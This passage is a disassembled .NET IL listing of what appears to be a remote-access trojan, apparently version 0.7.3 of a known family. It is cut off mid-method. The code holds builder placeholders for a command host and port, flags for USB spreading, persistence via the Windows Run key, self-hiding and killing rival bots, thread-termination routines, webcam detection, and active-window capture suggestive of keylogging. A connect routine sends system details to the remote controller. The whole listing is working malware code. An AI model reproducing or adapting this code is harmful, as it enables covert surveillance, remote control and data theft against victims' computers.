        IL_007e:  callvirt   instance bool [mscorlib]System.Collections.IEnumerator::MoveNext()
        IL_0083:  stloc.s    V_6
        IL_0085:  ldloc.s    V_6
        IL_0087:  brtrue.s   IL_0033

        IL_0089:  leave.s    IL_00aa

      }  // end .try
      finally
      {
        IL_008b:  nop
        IL_008c:  ldloc.2
        IL_008d:  isinst     [mscorlib]System.IDisposable
        IL_0092:  ldnull
        IL_0093:  cgt.un
        IL_0095:  stloc.s    V_7
        IL_0097:  ldloc.s    V_7
        IL_0099:  brfalse.s  IL_00a8

        IL_009b:  ldloc.2
        IL_009c:  isinst     [mscorlib]System.IDisposable
        IL_00a1:  callvirt   instance void [mscorlib]System.IDisposable::Dispose()
        IL_00a6:  nop
        IL_00a7:  nop
        IL_00a8:  nop
        IL_00a9:  endfinally
      }  // end handler
      IL_00aa:  nop
      IL_00ab:  nop
      IL_00ac:  nop
      IL_00ad:  leave.s    IL_00bc

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00af:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00b4:  nop
      IL_00b5:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00ba:  leave.s    IL_00bc

    }  // end handler
    IL_00bc:  nop
    IL_00bd:  ret
  } // end of method BotKillers::TerminateProcess

  .method private static pinvokeimpl("kernel32.dll" lasterr winapi) 
          bool  CloseHandle(native int hHandle) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("kernel32.dll" winapi) 
          native int  OpenThread(valuetype BotKillers/ThreadAccess dwDesiredAccess,
                                 bool bInheritHandle,
                                 uint32 dwThreadId) cil managed preservesig
  {
  }
  .method public static pinvokeimpl("kernel32.dll" lasterr winapi) 
          int32  SuspendThread(native int hThread) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("kernel32.dll" winapi) 
          bool  TerminateThread(native int hThread,
                                uint32 dwExitCode) cil managed preservesig
  {
  }
} // end of class BotKillers

.class private auto ansi sealed beforefieldinit j.OK
       extends [mscorlib]System.Object
{
  .custom instance void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.StandardModuleAttribute::.ctor() = ( 01 00 00 00 ) 
  .field public static string SLP
  .field private static uint8[] b
  .field public static bool BD
  .field public static class [System]System.Net.Sockets.TcpClient C
  .field public static bool Cn
  .field public static string DR
  .field public static string EXE
  .field public static class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer F
  .field public static class [mscorlib]System.IO.FileStream FS
  .field public static string H
  .field public static bool Idr
  .field public static bool Anti_CH
  .field public static bool IsF
  .field public static bool USB_SP
  .field public static bool Isu
  .field public static class j.kl kq
  .field private static string lastcap
  .field public static class [mscorlib]System.IO.FileInfo LO
  .field private static class [mscorlib]System.IO.MemoryStream MeM
  .field public static object MT
  .field public static string P
  .field public static object PLG
  .field public static string RG
  .field public static string sf
  .field public static string VN
  .field public static string VR
  .field public static string Y
  .field public static bool BOT_KILL
  .field public static bool HIDE_ME
  .field public static bool Persis
  .method private specialname rtspecialname static 
          void  .cctor() cil managed
  {
    // Code size       331 (0x14b)
    .maxstack  1
    IL_0000:  ldstr      "[SLP]"
    IL_0005:  stsfld     string j.OK::SLP
    IL_000a:  ldc.i4     0x1401
    IL_000f:  newarr     [mscorlib]System.Byte
    IL_0014:  stsfld     uint8[] j.OK::b
    IL_0019:  ldstr      "[BD]"
    IL_001e:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0023:  stsfld     bool j.OK::BD
    IL_0028:  ldnull
    IL_0029:  stsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
    IL_002e:  ldc.i4.0
    IL_002f:  stsfld     bool j.OK::Cn
    IL_0034:  ldstr      "[DR]"
    IL_0039:  stsfld     string j.OK::DR
    IL_003e:  ldstr      "[EXE]"
    IL_0043:  stsfld     string j.OK::EXE
    IL_0048:  newobj     instance void [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer::.ctor()
    IL_004d:  stsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
    IL_0052:  ldstr      "[H]"
    IL_0057:  stsfld     string j.OK::H
    IL_005c:  ldstr      "[Idr]"
    IL_0061:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0066:  stsfld     bool j.OK::Idr
    IL_006b:  ldstr      "[Anti_CH]"
    IL_0070:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0075:  stsfld     bool j.OK::Anti_CH
    IL_007a:  ldstr      "[Isf]"
    IL_007f:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0084:  stsfld     bool j.OK::IsF
    IL_0089:  ldstr      "[USB_SP]"
    IL_008e:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0093:  stsfld     bool j.OK::USB_SP
    IL_0098:  ldstr      "[Isu]"
    IL_009d:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_00a2:  stsfld     bool j.OK::Isu
    IL_00a7:  ldnull
    IL_00a8:  stsfld     class j.kl j.OK::kq
    IL_00ad:  ldstr      ""
    IL_00b2:  stsfld     string j.OK::lastcap
    IL_00b7:  call       class [mscorlib]System.Reflection.Assembly [mscorlib]System.Reflection.Assembly::GetEntryAssembly()
    IL_00bc:  callvirt   instance string [mscorlib]System.Reflection.Assembly::get_Location()
    IL_00c1:  newobj     instance void [mscorlib]System.IO.FileInfo::.ctor(string)
    IL_00c6:  stsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
    IL_00cb:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
    IL_00d0:  stsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
    IL_00d5:  ldnull
    IL_00d6:  stsfld     object j.OK::MT
    IL_00db:  ldstr      "[P]"
    IL_00e0:  stsfld     string j.OK::P
    IL_00e5:  ldnull
    IL_00e6:  stsfld     object j.OK::PLG
    IL_00eb:  ldstr      "[EXE]"
    IL_00f0:  stsfld     string j.OK::RG
    IL_00f5:  ldstr      "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    IL_00fa:  stsfld     string j.OK::sf
    IL_00ff:  ldstr      "[VN]"
    IL_0104:  stsfld     string j.OK::VN
    IL_0109:  ldstr      "0.7.3"
    IL_010e:  stsfld     string j.OK::VR
    IL_0113:  ldstr      "[Y]"
    IL_0118:  stsfld     string j.OK::Y
    IL_011d:  ldstr      "[BOTKILL]"
    IL_0122:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0127:  stsfld     bool j.OK::BOT_KILL
    IL_012c:  ldstr      "[HIDE_ME]"
    IL_0131:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0136:  stsfld     bool j.OK::HIDE_ME
    IL_013b:  ldstr      "[Persis]"
    IL_0140:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(string)
    IL_0145:  stsfld     bool j.OK::Persis
    IL_014a:  ret
  } // end of method OK::.cctor

  .method public specialname rtspecialname 
          instance void  .ctor() cil managed
  {
    // Code size       7 (0x7)
    .maxstack  8
    IL_0000:  ldarg.0
    IL_0001:  call       instance void [mscorlib]System.Object::.ctor()
    IL_0006:  ret
  } // end of method OK::.ctor

  .method private static void  _Lambda__1(object a0) cil managed
  {
    .custom instance void [mscorlib]System.Diagnostics.DebuggerStepThroughAttribute::.ctor() = ( 01 00 00 00 ) 
    .custom instance void [mscorlib]System.Runtime.CompilerServices.CompilerGeneratedAttribute::.ctor() = ( 01 00 00 00 ) 
    // Code size       14 (0xe)
    .maxstack  8
    IL_0000:  nop
    IL_0001:  ldarg.0
    IL_0002:  castclass  uint8[]
    IL_0007:  call       void j.OK::Ind(uint8[])
    IL_000c:  nop
    IL_000d:  ret
  } // end of method OK::_Lambda__1

  .method private static void  _Lambda__2(object a0,
                                          class [System]Microsoft.Win32.SessionEndingEventArgs a1) cil managed
  {
    .custom instance void [mscorlib]System.Diagnostics.DebuggerStepThroughAttribute::.ctor() = ( 01 00 00 00 ) 
    .custom instance void [mscorlib]System.Runtime.CompilerServices.CompilerGeneratedAttribute::.ctor() = ( 01 00 00 00 ) 
    // Code size       8 (0x8)
    .maxstack  8
    IL_0000:  nop
    IL_0001:  call       void j.OK::ED()
    IL_0006:  nop
    IL_0007:  ret
  } // end of method OK::_Lambda__2

  .method public static string  ACT() cil managed
  {
    // Code size       125 (0x7d)
    .maxstack  3
    .locals init ([0] string ACT,
             [1] string str,
             [2] native int foregroundWindow,
             [3] string winTitle,
             [4] bool V_4,
             [5] class [mscorlib]System.Exception exception1,
             [6] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       native int j.OK::GetForegroundWindow()
      IL_0007:  stloc.2
      IL_0008:  ldloc.2
      IL_0009:  ldsfld     native int [mscorlib]System.IntPtr::Zero
      IL_000e:  call       bool [mscorlib]System.IntPtr::op_Equality(native int,
                                                                     native int)
      IL_0013:  stloc.s    V_4
      IL_0015:  ldloc.s    V_4
      IL_0017:  brfalse.s  IL_0021

      IL_0019:  ldstr      ""
      IL_001e:  stloc.0
      IL_001f:  leave.s    IL_007b

      IL_0021:  nop
      IL_0022:  ldloc.2
      IL_0023:  call       int64 [mscorlib]System.IntPtr::op_Explicit(native int)
      IL_0028:  call       int32 j.OK::GetWindowTextLength(int64)
      IL_002d:  ldc.i4.1
      IL_002e:  add.ovf
      IL_002f:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::Space(int32)
      IL_0034:  stloc.3
      IL_0035:  ldloc.2
      IL_0036:  ldloca.s   winTitle
      IL_0038:  ldloc.3
      IL_0039:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_003e:  call       int32 j.OK::GetWindowText(native int,
                                                     string&,
                                                     int32)
      IL_0043:  pop
      IL_0044:  ldloca.s   winTitle
      IL_0046:  call       string j.OK::ENB(string&)
      IL_004b:  stloc.1
      IL_004c:  leave.s    IL_0076

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_004e:  dup
      IL_004f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0054:  stloc.s    exception1
      IL_0056:  nop
      IL_0057:  ldloc.s    exception1
      IL_0059:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_005e:  nop
      IL_005f:  ldloc.s    exception1
      IL_0061:  stloc.s    exception
      IL_0063:  ldstr      ""
      IL_0068:  stloc.1
      IL_0069:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_006e:  nop
      IL_006f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0074:  leave.s    IL_0076

    }  // end handler
    IL_0076:  nop
    IL_0077:  ldloc.1
    IL_0078:  stloc.0
    IL_0079:  br.s       IL_007b

    IL_007b:  ldloc.0
    IL_007c:  ret
  } // end of method OK::ACT

  .method public static string  BS(uint8[]& B) cil managed
  {
    // Code size       18 (0x12)
    .maxstack  2
    .locals init ([0] string BS)
    IL_0000:  nop
    IL_0001:  call       class [mscorlib]System.Text.Encoding [mscorlib]System.Text.Encoding::get_UTF8()
    IL_0006:  ldarg.0
    IL_0007:  ldind.ref
    IL_0008:  callvirt   instance string [mscorlib]System.Text.Encoding::GetString(uint8[])
    IL_000d:  stloc.0
    IL_000e:  br.s       IL_0010

    IL_0010:  ldloc.0
    IL_0011:  ret
  } // end of method OK::BS

  .method public static bool  Cam() cil managed
  {
    // Code size       101 (0x65)
    .maxstack  5
    .locals init ([0] bool Cam,
             [1] int32 num,
             [2] string lpszVer,
             [3] bool V_3,
             [4] string V_4,
             [5] bool V_5,
             [6] class [mscorlib]System.Exception exception1,
             [7] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldc.i4.0
      IL_0003:  stloc.1
      IL_0004:  nop
      IL_0005:  ldnull
      IL_0006:  stloc.2
      IL_0007:  ldloc.1
      IL_0008:  conv.ovf.i2
      IL_0009:  ldc.i4.s   100
      IL_000b:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::Space(int32)
      IL_0010:  stloc.s    V_4
      IL_0012:  ldloca.s   V_4
      IL_0014:  ldc.i4.s   100
      IL_0016:  ldloca.s   lpszVer
      IL_0018:  ldc.i4.s   100
      IL_001a:  call       bool j.OK::capGetDriverDescriptionA(int16,
                                                               string&,
                                                               int32,
                                                               string&,
                                                               int32)
      IL_001f:  stloc.3
      IL_0020:  ldloc.3
      IL_0021:  brfalse.s  IL_0027

      IL_0023:  ldc.i4.1
      IL_0024:  stloc.0
      IL_0025:  leave.s    IL_0063

      IL_0027:  nop
      IL_0028:  ldloc.1
      IL_0029:  ldc.i4.1
      IL_002a:  add.ovf
      IL_002b:  stloc.1
      IL_002c:  nop
      IL_002d:  ldloc.1
      IL_002e:  ldc.i4.4
      IL_002f:  cgt
      IL_0031:  ldc.i4.0
      IL_0032:  ceq
      IL_0034:  stloc.s    V_5
      IL_0036:  ldloc.s    V_5
      IL_0038:  brtrue.s   IL_0004

      IL_003a:  leave.s    IL_005e

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_003c:  dup
      IL_003d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0042:  stloc.s    exception1
      IL_0044:  nop
      IL_0045:  ldloc.s    exception1
      IL_0047:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_004c:  nop
      IL_004d:  ldloc.s    exception1
      IL_004f:  stloc.s    exception
      IL_0051:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0056:  nop
      IL_0057:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_005c:  leave.s    IL_005e

    }  // end handler
    IL_005e:  nop
    IL_005f:  ldc.i4.0
    IL_0060:  stloc.0
    IL_0061:  br.s       IL_0063

    IL_0063:  ldloc.0
    IL_0064:  ret
  } // end of method OK::Cam

  .method public static pinvokeimpl("avicap32.dll" nomangle ansi lasterr winapi) 
          bool  capGetDriverDescriptionA(int16 wDriver,
                                         string&  marshal( byvalstr) lpszName,
                                         int32 cbName,
                                         string&  marshal( byvalstr) lpszVer,
                                         int32 cbVer) cil managed preservesig
  {
  }
  .method private static bool  CompDir(class [mscorlib]System.IO.FileInfo F1,
                                       class [mscorlib]System.IO.FileInfo F2) cil managed
  {
    // Code size       161 (0xa1)
    .maxstack  3
    .locals init ([0] bool CompDir,
             [1] bool V_1,
             [2] class [mscorlib]System.IO.DirectoryInfo directory,
             [3] class [mscorlib]System.IO.DirectoryInfo parent,
             [4] bool V_4,
             [5] bool V_5,
             [6] bool V_6,
             [7] bool V_7)
    IL_0000:  nop
    IL_0001:  ldarg.0
    IL_0002:  callvirt   instance string [mscorlib]System.IO.FileInfo::get_Name()
    IL_0007:  callvirt   instance string [mscorlib]System.String::ToLower()
    IL_000c:  ldarg.1
    IL_000d:  callvirt   instance string [mscorlib]System.IO.FileInfo::get_Name()
    IL_0012:  callvirt   instance string [mscorlib]System.String::ToLower()
    IL_0017:  ldc.i4.0
    IL_0018:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                      string,
                                                                                                                      bool)
    IL_001d:  ldc.i4.0
    IL_001e:  ceq
    IL_0020:  stloc.1
    IL_0021:  ldloc.1
    IL_0022:  brfalse.s  IL_009a

    IL_0024:  ldarg.0
    IL_0025:  callvirt   instance class [mscorlib]System.IO.DirectoryInfo [mscorlib]System.IO.FileInfo::get_Directory()
    IL_002a:  stloc.2
    IL_002b:  ldarg.1
    IL_002c:  callvirt   instance class [mscorlib]System.IO.DirectoryInfo [mscorlib]System.IO.FileInfo::get_Directory()
    IL_0031:  stloc.3
    IL_0032:  nop
    IL_0033:  ldloc.2
    IL_0034:  callvirt   instance string [mscorlib]System.IO.DirectoryInfo::get_Name()
    IL_0039:  callvirt   instance string [mscorlib]System.String::ToLower()
    IL_003e:  ldloc.3
    IL_003f:  callvirt   instance string [mscorlib]System.IO.DirectoryInfo::get_Name()
    IL_0044:  callvirt   instance string [mscorlib]System.String::ToLower()
    IL_0049:  ldc.i4.0
    IL_004a:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                      string,
                                                                                                                      bool)
    IL_004f:  ldc.i4.0
    IL_0050:  cgt.un
    IL_0052:  stloc.s    V_4
    IL_0054:  ldloc.s    V_4
    IL_0056:  brfalse.s  IL_005c

    IL_0058:  ldc.i4.0
    IL_0059:  stloc.0
    IL_005a:  br.s       IL_009f

    IL_005c:  nop
    IL_005d:  ldloc.2
    IL_005e:  callvirt   instance class [mscorlib]System.IO.DirectoryInfo [mscorlib]System.IO.DirectoryInfo::get_Parent()
    IL_0063:  stloc.2
    IL_0064:  ldloc.3
    IL_0065:  callvirt   instance class [mscorlib]System.IO.DirectoryInfo [mscorlib]System.IO.DirectoryInfo::get_Parent()
    IL_006a:  stloc.3
    IL_006b:  ldloc.2
    IL_006c:  ldnull
    IL_006d:  ceq
    IL_006f:  ldloc.3
    IL_0070:  ldnull
    IL_0071:  ceq
    IL_0073:  and
    IL_0074:  stloc.s    V_5
    IL_0076:  ldloc.s    V_5
    IL_0078:  brfalse.s  IL_007e

    IL_007a:  ldc.i4.1
    IL_007b:  stloc.0
    IL_007c:  br.s       IL_009f

    IL_007e:  nop
    IL_007f:  ldloc.2
    IL_0080:  ldnull
    IL_0081:  ceq
    IL_0083:  stloc.s    V_6
    IL_0085:  ldloc.s    V_6
    IL_0087:  brfalse.s  IL_008d

    IL_0089:  ldc.i4.0
    IL_008a:  stloc.0
    IL_008b:  br.s       IL_009f

    IL_008d:  nop
    IL_008e:  nop
    IL_008f:  ldloc.3
    IL_0090:  ldnull
    IL_0091:  cgt.un
    IL_0093:  stloc.s    V_7
    IL_0095:  ldloc.s    V_7
    IL_0097:  brtrue.s   IL_0032

    IL_0099:  nop
    IL_009a:  nop
    IL_009b:  ldc.i4.0
    IL_009c:  stloc.0
    IL_009d:  br.s       IL_009f

    IL_009f:  ldloc.0
    IL_00a0:  ret
  } // end of method OK::CompDir

  .method public static bool  connect() cil managed
  {
    // Code size       739 (0x2e3)
    .maxstack  4
    .locals init ([0] bool connect,
             [1] class [mscorlib]System.IO.FileInfo lO,
             [2] object V_2,
             [3] bool V_3,
             [4] class [mscorlib]System.Exception exception1,
             [5] class [mscorlib]System.Exception exception,
             [6] class [mscorlib]System.Exception exception6,
             [7] class [mscorlib]System.Exception exception2,
             [8] class [mscorlib]System.Exception exception7,
             [9] class [mscorlib]System.Exception exception3,
             [10] string str,
             [11] bool V_11,
             [12] string V_12,
             [13] class [mscorlib]System.Exception exception8,
             [14] class [mscorlib]System.Exception exception4,
             [15] class [mscorlib]System.Exception exception9,
             [16] class [mscorlib]System.Exception exception5)
    IL_0000:  nop
    IL_0001:  ldc.i4.0
    IL_0002:  stsfld     bool j.OK::Cn
    IL_0007:  ldc.i4     0x7d0
    IL_000c:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
    IL_0011:  nop
    IL_0012:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
    IL_0017:  stloc.1
    IL_0018:  nop
    IL_0019:  ldloc.1
    IL_001a:  stloc.2
    IL_001b:  ldloc.2
    IL_001c:  call       void [mscorlib]System.Threading.Monitor::Enter(object)
    IL_0021:  nop
    .try
    {
      .try
      {
        IL_0022:  nop
        IL_0023:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_0028:  ldnull
        IL_0029:  cgt.un
        IL_002b:  stloc.3
        IL_002c:  ldloc.3
        IL_002d:  brfalse.s  IL_0067

        .try
        {
          IL_002f:  nop
          IL_0030:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
          IL_0035:  callvirt   instance void [System]System.Net.Sockets.TcpClient::Close()
          IL_003a:  nop
          IL_003b:  ldnull
          IL_003c:  stsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
          IL_0041:  leave.s    IL_0065

        }  // end .try
        catch [mscorlib]System.Exception 
        {
          IL_0043:  dup
          IL_0044:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
          IL_0049:  stloc.s    exception1
          IL_004b:  nop
          IL_004c:  ldloc.s    exception1
          IL_004e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
          IL_0053:  nop
          IL_0054:  ldloc.s    exception1
          IL_0056:  stloc.s    exception
          IL_0058:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
          IL_005d:  nop
          IL_005e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
          IL_0063:  leave.s    IL_0065

        }  // end handler
        IL_0065:  nop
        IL_0066:  nop
        IL_0067:  nop
        .try
        {
          IL_0068:  nop
          IL_0069:  ldsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
          IL_006e:  callvirt   instance void [mscorlib]System.IO.Stream::Dispose()
          IL_0073:  nop
          IL_0074:  leave.s    IL_0098

        }  // end .try
        catch [mscorlib]System.Exception 
        {
          IL_0076:  dup
          IL_0077:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
          IL_007c:  stloc.s    exception6
          IL_007e:  nop
          IL_007f:  ldloc.s    exception6
          IL_0081:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
          IL_0086:  nop
          IL_0087:  ldloc.s    exception6
          IL_0089:  stloc.s    exception2
          IL_008b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
          IL_0090:  nop
          IL_0091:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
          IL_0096:  leave.s    IL_0098

        }  // end handler
        IL_0098:  nop
        IL_0099:  leave.s    IL_00bd

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_009b:  dup
        IL_009c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_00a1:  stloc.s    exception7
        IL_00a3:  nop
        IL_00a4:  ldloc.s    exception7
        IL_00a6:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_00ab:  nop
        IL_00ac:  ldloc.s    exception7
        IL_00ae:  stloc.s    exception3
        IL_00b0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_00b5:  nop
        IL_00b6:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_00bb:  leave.s    IL_00bd

      }  // end handler
      IL_00bd:  nop
      .try
      {
        IL_00be:  nop
        IL_00bf:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
        IL_00c4:  stsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
        IL_00c9:  newobj     instance void [System]System.Net.Sockets.TcpClient::.ctor()
        IL_00ce:  stsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_00d3:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_00d8:  ldc.i4     0x32000
        IL_00dd:  callvirt   instance void [System]System.Net.Sockets.TcpClient::set_ReceiveBufferSize(int32)
        IL_00e2:  nop
        IL_00e3:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_00e8:  ldc.i4     0x32000
        IL_00ed:  callvirt   instance void [System]System.Net.Sockets.TcpClient::set_SendBufferSize(int32)
        IL_00f2:  nop
        IL_00f3:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_00f8:  callvirt   instance class [System]System.Net.Sockets.Socket [System]System.Net.Sockets.TcpClient::get_Client()
        IL_00fd:  ldc.i4     0x2710
        IL_0102:  callvirt   instance void [System]System.Net.Sockets.Socket::set_SendTimeout(int32)
        IL_0107:  nop
        IL_0108:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_010d:  callvirt   instance class [System]System.Net.Sockets.Socket [System]System.Net.Sockets.TcpClient::get_Client()
        IL_0112:  ldc.i4     0x2710
        IL_0117:  callvirt   instance void [System]System.Net.Sockets.Socket::set_ReceiveTimeout(int32)
        IL_011c:  nop
        IL_011d:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_0122:  ldsfld     string j.OK::H
        IL_0127:  ldsfld     string j.OK::P
        IL_012c:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToInteger(string)
        IL_0131:  callvirt   instance void [System]System.Net.Sockets.TcpClient::Connect(string,
                                                                                         int32)
        IL_0136:  nop
        IL_0137:  ldc.i4.1
        IL_0138:  stsfld     bool j.OK::Cn
        IL_013d:  call       string j.OK::inf()
        IL_0142:  call       bool j.OK::Send(string)
        IL_0147:  pop
        .try
        {
          IL_0148:  nop
          IL_0149:  ldstr      "vn"
          IL_014e:  ldstr      ""
          IL_0153:  call       object j.OK::GTV(string,
                                                object)
          IL_0158:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
          IL_015d:  ldstr      ""
          IL_0162:  ldc.i4.0
          IL_0163:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::ConditionalCompareObjectEqual(object,
                                                                                                                                           object,
                                                                                                                                           bool)
          IL_0168:  stloc.s    V_11
          IL_016a:  ldloc.s    V_11
          IL_016c:  brfalse.s  IL_0189

          IL_016e:  ldloc.s    str
          IL_0170:  ldsflda    string j.OK::VN
          IL_0175:  call       string j.OK::DEB(string&)
          IL_017a:  ldstr      "\r\n"
          IL_017f:  call       string [mscorlib]System.String::Concat(string,
                                                                      string,
                                                                      string)
          IL_0184:  stloc.s    str
          IL_0186:  nop
          IL_0187:  br.s       IL_01bb

          IL_0189:  nop
          IL_018a:  ldloc.s    str
          IL_018c:  ldstr      "vn"
          IL_0191:  ldstr      ""
          IL_0196:  call       object j.OK::GTV(string,
                                                object)
          IL_019b:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
          IL_01a0:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(object)
          IL_01a5:  stloc.s    V_12
          IL_01a7:  ldloca.s   V_12
          IL_01a9:  call       string j.OK::DEB(string&)
          IL_01ae:  ldstr      "\r\n"
          IL_01b3:  call       string [mscorlib]System.String::Concat(string,
                                                                      string,
                                                                      string)
          IL_01b8:  stloc.s    str
          IL_01ba:  nop
          IL_01bb:  ldc.i4.s   16
          IL_01bd:  newarr     [mscorlib]System.String
          IL_01c2:  dup
          IL_01c3:  ldc.i4.0
          IL_01c4:  ldloc.s    str
          IL_01c6:  stelem.ref
          IL_01c7:  dup
          IL_01c8:  ldc.i4.1
          IL_01c9:  ldsfld     string j.OK::H
          IL_01ce:  stelem.ref
          IL_01cf:  dup
          IL_01d0:  ldc.i4.2
          IL_01d1:  ldstr      ":"
          IL_01d6:  stelem.ref
          IL_01d7:  dup
          IL_01d8:  ldc.i4.3
          IL_01d9:  ldsfld     string j.OK::P
          IL_01de:  stelem.ref
          IL_01df:  dup
          IL_01e0:  ldc.i4.4
          IL_01e1:  ldstr      "\r\n"
          IL_01e6:  stelem.ref
          IL_01e7:  dup
          IL_01e8:  ldc.i4.5
          IL_01e9:  ldsfld     string j.OK::DR
          IL_01ee:  stelem.ref
          IL_01ef:  dup
          IL_01f0:  ldc.i4.6
          IL_01f1:  ldstr      "\r\n"
          IL_01f6:  stelem.ref
          IL_01f7:  dup
          IL_01f8:  ldc.i4.7
          IL_01f9:  ldsfld     string j.OK::EXE
          IL_01fe:  stelem.ref
          IL_01ff:  dup
          IL_0200:  ldc.i4.8
          IL_0201:  ldstr      "\r\n"
          IL_0206:  stelem.ref
          IL_0207:  dup
          IL_0208:  ldc.i4.s   9
          IL_020a:  ldsfld     bool j.OK::Idr
          IL_020f:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(bool)
          IL_0214:  stelem.ref
          IL_0215:  dup
          IL_0216:  ldc.i4.s   10
          IL_0218:  ldstr      "\r\n"
          IL_021d:  stelem.ref
          IL_021e:  dup
          IL_021f:  ldc.i4.s   11
          IL_0221:  ldsfld     bool j.OK::IsF
